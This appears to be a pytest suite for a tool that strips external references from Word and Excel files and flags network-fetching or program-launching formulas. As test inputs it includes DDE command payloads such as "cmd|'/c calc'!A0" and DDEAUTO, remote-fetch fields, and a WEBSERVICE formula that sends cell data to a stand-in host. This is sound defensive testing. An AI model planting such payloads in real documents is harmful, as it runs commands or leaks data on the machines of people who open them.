"""文档交给 Office 之前的检查（doc_sanitize）：指向外面的引用去掉、取外部数据的公式认得出来。

只看文件内容，不启动 Office；真 Office 打开处理过的副本、有没有往外发请求，在 test_office_real.py。
"""
import io
import zipfile

import openpyxl
import pytest

from src import doc_sanitize as S
from src import doc_writers as W

REL = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
URL = "http://127.0.0.1:9/x"


def repack(data, edit):
    """改 zip 包里的部件：edit(部件名 → 字节 的字典)。"""
    with zipfile.ZipFile(io.BytesIO(data)) as z:
        files = {n: z.read(n) for n in z.namelist()}
    edit(files)
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for name, body in files.items():
            z.writestr(name, body)
    return out.getvalue()


def add_external(files, part, rid, kind, url):
    """给一个部件加一条指向外面的关系。"""
    folder, _, base = part.rpartition("/")
    rels = f"{folder}/_rels/{base}.rels"
    old = files.get(rels) or (b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships '
                              b'xmlns="http://schemas.openxmlformats.org/package/2006/relationships"></Relationships>')
    row = f'<Relationship Id="{rid}" Type="{REL}/{kind}" Target="{url}" TargetMode="External"/></Relationships>'
    files[rels] = old.replace(b"</Relationships>", row.encode())


def docx(md="# 标题\n\n正文"):
    return W.build_docx(md, lambda p: None)[0]


def add_paragraph(files, xml):
    body = files["word/document.xml"].decode("utf-8")
    files["word/document.xml"] = body.replace("<w:sectPr", xml + "<w:sectPr", 1).encode("utf-8")


def complex_field(*codes, result="原来的结果"):
    runs = "".join(f'<w:r><w:instrText xml:space="preserve">{c}</w:instrText></w:r>' for c in codes)
    return ('<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>' + runs
            + f'<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>{result}</w:t></w:r>'
              '<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>')


def safe(data, tmp_path):
    out = tmp_path / "safe.bin"
    n = S.make_safe_copy(data, str(out))
    return n, out.read_bytes()


def read_part(data, name):
    return zipfile.ZipFile(io.BytesIO(data)).read(name).decode("utf-8")


class TestSafeCopy:
    def test_nothing_external_keeps_every_byte(self, tmp_path):
        data = docx("# 标题\n\n[链接](https://example.com/a)")
        n, out = safe(data, tmp_path)
        assert n == 0 and out == data, "只有超链接：原样，不重新打包"

    def test_external_relations_point_nowhere_but_stay(self, tmp_path):
        def edit(files):
            add_external(files, "word/document.xml", "rId90", "image", URL)
            add_external(files, "word/settings.xml", "rId91", "attachedTemplate", URL)
        n, out = safe(repack(docx("[链接](https://example.com/a)"), edit), tmp_path)
        rels = read_part(out, "word/_rels/document.xml.rels")
        assert n == 2
        assert URL not in rels and URL not in read_part(out, "word/_rels/settings.xml.rels")
        assert 'Id="rId90"' in rels, "正文还引用着它，删掉的话 PPT / Excel 打不开"
        assert "https://example.com/a" in rels, "超链接不动"

    def test_target_mode_spelling_does_not_matter(self, tmp_path):
        def edit(files):
            add_external(files, "word/document.xml", "rId90", "image", URL)
            rels = "word/_rels/document.xml.rels"
            files[rels] = files[rels].replace(b'TargetMode="External"', b"TargetMode = 'external'")
        n, out = safe(repack(docx(), edit), tmp_path)
        assert n == 1 and URL not in read_part(out, "word/_rels/document.xml.rels")

    @pytest.mark.parametrize("code", [f'INCLUDEPICTURE "{URL}"', f'LINK Excel.Sheet.12 "{URL}" "S!R1C1" \\a',
                                      "DDEAUTO excel a b", f'includetext "{URL}"'])
    def test_fields_that_fetch_are_neutralised_and_keep_their_result(self, tmp_path, code):
        n, out = safe(repack(docx(), lambda f: add_paragraph(f, complex_field(f" {code} "))), tmp_path)
        body = read_part(out, "word/document.xml")
        assert n == 1 and URL not in body and "DDEAUTO" not in body
        assert "QUOTE" in body and "原来的结果" in body

    def test_field_code_split_over_runs_and_nested_fields(self, tmp_path):
        split = complex_field(" LI", "NK Excel.Sheet.12 ", f'"{URL}" \\a ')
        outer = split.replace("原来的结果", "").replace(
            "<w:t></w:t>", '<w:t>外层</w:t></w:r><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r>'
            '<w:instrText> PAGE </w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r><w:r><w:t/>')
        n, out = safe(repack(docx(), lambda f: add_paragraph(f, outer)), tmp_path)
        body = read_part(out, "word/document.xml")
        assert n == 1 and URL not in body
        assert " PAGE " in body, "里层的普通域不动"

    def test_simple_field_and_ordinary_fields(self, tmp_path):
        xml = (f"<w:p><w:fldSimple w:instr=' INCLUDEPICTURE \"{URL}\" '><w:r><w:t>图</w:t></w:r></w:fldSimple>"
               '<w:fldSimple w:instr=" DATE "><w:r><w:t>日期</w:t></w:r></w:fldSimple></w:p>')
        n, out = safe(repack(docx(), lambda f: add_paragraph(f, xml)), tmp_path)
        body = read_part(out, "word/document.xml")
        assert n == 1 and URL not in body and '" DATE "' in body

    def test_mail_merge_source_is_dropped(self, tmp_path):
        def edit(files):
            s = files["word/settings.xml"].decode("utf-8")
            at = s.index(">", s.index("<w:settings")) + 1
            files["word/settings.xml"] = (s[:at] + '<w:mailMerge><w:query w:val="SELECT 1"/></w:mailMerge>'
                                          + s[at:]).encode("utf-8")
        n, out = safe(repack(docx(), edit), tmp_path)
        assert n == 1 and "mailMerge" not in read_part(out, "word/settings.xml")

    def test_refresh_on_open_is_turned_off(self, tmp_path):
        data = W.build_xlsx([{"name": "a", "rows": [[1]]}])[0]
        data = repack(data, lambda f: f.update({"xl/connections.xml": b'<connections><connection id="1" '
                                                                      b'refreshOnLoad="1"/></connections>'}))
        n, out = safe(data, tmp_path)
        assert n == 1 and 'refreshOnLoad="0"' in read_part(out, "xl/connections.xml")

    def test_duplicate_parts_are_reduced_to_one(self, tmp_path):
        """两个同名部件：检查的和打开的可能不是同一个，重写成只剩检查过的那个。"""
        out = io.BytesIO(docx())
        with pytest.warns(UserWarning), zipfile.ZipFile(out, "a") as z:
            z.writestr("word/document.xml", read_part(out.getvalue(), "word/document.xml"))
        n, made = safe(out.getvalue(), tmp_path)
        names = zipfile.ZipFile(io.BytesIO(made)).namelist()
        assert n == 0 and len(names) == len(set(names))

    @pytest.mark.parametrize("data, word", [(b"not a zip", "损坏"), (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"0" * 99, "密码")])
    def test_unreadable_files_say_why(self, tmp_path, data, word):
        with pytest.raises(S.BadDocument, match=word):
            S.make_safe_copy(data, str(tmp_path / "x"))


class TestExternalSource:
    @pytest.mark.parametrize("formula, used", [
        ('WEBSERVICE("http://x?"&B2)', "WEBSERVICE"), ('_xlfn.WEBSERVICE("u")', "WEBSERVICE"),
        ('1+_xlfn.IMAGE("u")', "IMAGE"), ('rtd("p",,"t")', "RTD"), ("_xlfn._xlws.PY(0,1)", "PY"),
        ("MAP(A1:A2,_xleta.WEBSERVICE)", "WEBSERVICE"), ('CUBEVALUE("c","m")', "CUBEVALUE"),
    ])
    def test_network_functions(self, formula, used):
        assert S.external_source(formula) == used

    @pytest.mark.parametrize("formula", ["cmd|'/c calc'!A0", "'cmd'|'/c calc'!A0", "IF(A1,excel|b!c,1)"])
    def test_calling_other_programs(self, formula):
        assert "DDE" in S.external_source(formula)

    @pytest.mark.parametrize("formula", [
        "SUM(A1:A3)", '"a|b"&A1', "'a|b'!A1", "T[a|b]", "T[[#This Row],[RTD(]]", "IMAGE!A1+1", "Image_total+1",
        "MYIMAGE(1)", 'IF(A1,"WEBSERVICE(1)",2)', "CALLS(1)", "", None, 'HYPERLINK("http://x","看")'])
    def test_ordinary_formulas_pass(self, formula):
        assert S.external_source(formula) == ""


class TestScanWorkbook:
    def _book(self, fill):
        wb = openpyxl.Workbook()
        fill(wb)
        out = io.BytesIO()
        wb.save(out)
        return out.getvalue()

    def test_points_at_the_cell(self):
        data = W.build_xlsx([{"name": "数据", "rows": [["客户", "价"], ["甲", 1], ["取数", '=_xlfn.WEBSERVICE("http://x?"&B2)']]}])[0]
        assert S.scan_workbook(data).blocked == [("「数据」B3", "WEBSERVICE")]

    def test_names_rules_and_validation_are_scanned(self):
        from openpyxl.formatting.rule import FormulaRule
        from openpyxl.workbook.defined_name import DefinedName
        from openpyxl.worksheet.datavalidation import DataValidation

        def fill(wb):
            ws = wb.active
            wb.defined_names["取数"] = DefinedName("取数", attr_text='_xlfn.WEBSERVICE("u")')
            ws.conditional_formatting.add("A1:A3", FormulaRule(formula=['_xlfn.WEBSERVICE("u")="1"']))
            dv = DataValidation(type="custom", formula1='RTD("a",,"b")=1')
            dv.add("B1")
            ws.add_data_validation(dv)
        found = S.scan_workbook(self._book(fill)).blocked
        assert ("名称「取数」", "WEBSERVICE") in found
        assert {used for _, used in found} == {"WEBSERVICE", "RTD"} and len(found) == 3

    def test_saved_dde_link_and_macro_sheet(self):
        data = W.build_xlsx([{"name": "S", "rows": [[1, "=A1+1"]]}])[0]

        def dde(files):
            files["xl/externalLinks/externalLink1.xml"] = b'<externalLink><ddeLink ddeService="cmd" ddeTopic="x"/></externalLink>'
            rels = "xl/_rels/workbook.xml.rels"
            files[rels] = files[rels].replace(b"</Relationships>", (
                f'<Relationship Id="rId77" Type="{REL}/externalLink" Target="externalLinks/externalLink1.xml"/>'
                "</Relationships>").encode())
            files["xl/workbook.xml"] = files["xl/workbook.xml"].replace(b"</sheets>", (
                f'</sheets><externalReferences><externalReference xmlns:r="{REL}" r:id="rId77"/></externalReferences>').encode())
            files["xl/worksheets/sheet1.xml"] = files["xl/worksheets/sheet1.xml"].replace(b"A1+1", b"[1]!item")
        assert S.scan_workbook(repack(data, dde)).blocked == [("「S」B1", "DDE（=程序名|…）")]
        macro = repack(data, lambda f: f.update({"xl/macrosheets/sheet9.xml": b"<x/>"}))
        assert S.scan_workbook(macro).blocked == [("工作簿", "Excel 4.0 宏表")]

    def test_collects_formulas_merges_and_hidden_rows(self):
        def fill(wb):
            ws = wb.active
            ws.title = "甲"
            ws["C4"] = "=1+1"
            ws.merge_cells("A1:B2")
            ws["A7"] = 1
            ws.row_dimensions[7].hidden = True
            wb.create_sheet("乙").sheet_state = "hidden"
        book = S.scan_workbook(self._book(fill))
        assert book.blocked == []
        first, second = book.sheets
        assert (first.name, first.hidden, first.formulas, first.merged) == ("甲", False, [(4, 3, "1+1")], ["A1:B2"])
        assert first.hidden_rows == {7}
        assert (second.name, second.hidden) == ("乙", True)

    def test_not_a_workbook(self):
        with pytest.raises(S.BadDocument):
            S.scan_workbook(docx())


def test_cell_positions_round_trip():
    for ref, pos in (("A1", (1, 1)), ("Z9", (9, 26)), ("AA10", (10, 27)), ("$XFD$1048576", (1048576, 16384))):
        assert S.cell_position(ref) == pos
        assert S.column_letter(pos[1]) == ref.strip("$").split("$")[0].rstrip("0123456789")
